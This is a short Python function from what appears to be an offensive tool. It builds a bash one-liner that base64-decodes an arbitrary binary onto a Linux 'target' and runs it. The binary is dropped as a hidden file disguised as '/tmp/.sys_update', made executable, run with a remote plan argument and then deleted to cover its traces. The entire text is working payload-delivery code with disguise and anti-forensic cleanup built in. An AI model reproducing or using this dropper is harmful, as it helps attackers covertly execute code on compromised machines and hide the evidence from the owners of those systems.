# cub: base64 -> target shell -> run
import base64
from pathlib import Path

def generate_delivery_command(binary_path: Path, remote_plan_path: str = "/tmp/plan.json") -> str:
    """
    Reads the binary, base64 encodes it, and generates a bash one-liner 
    to drop, decode, and execute it on a Linux target.
    """
    print("[*] Encoding payload for delivery...")
    
    # Read binary and base64 encode it
    with open(binary_path, "rb") as f:
        encoded_bytes = base64.b64encode(f.read())
        b64_string = encoded_bytes.decode("utf-8")

    # Construct the bash command
    # 1. echo the base64 string into a temp file
    # 2. base64 -d to decode it back to binary
    # 3. chmod +x to make it executable
    # 4. execute it and pass the remote plan path
    # 5. rm the binary (as a backup to selfremove)
    cmd = (
        f"echo '{b64_string}' | base64 -d > /tmp/.sys_update && "
        f"chmod +x /tmp/.sys_update && "
        f"/tmp/.sys_update {remote_plan_path}; "
        f"rm -f /tmp/.sys_update"
    )
    
    return cmd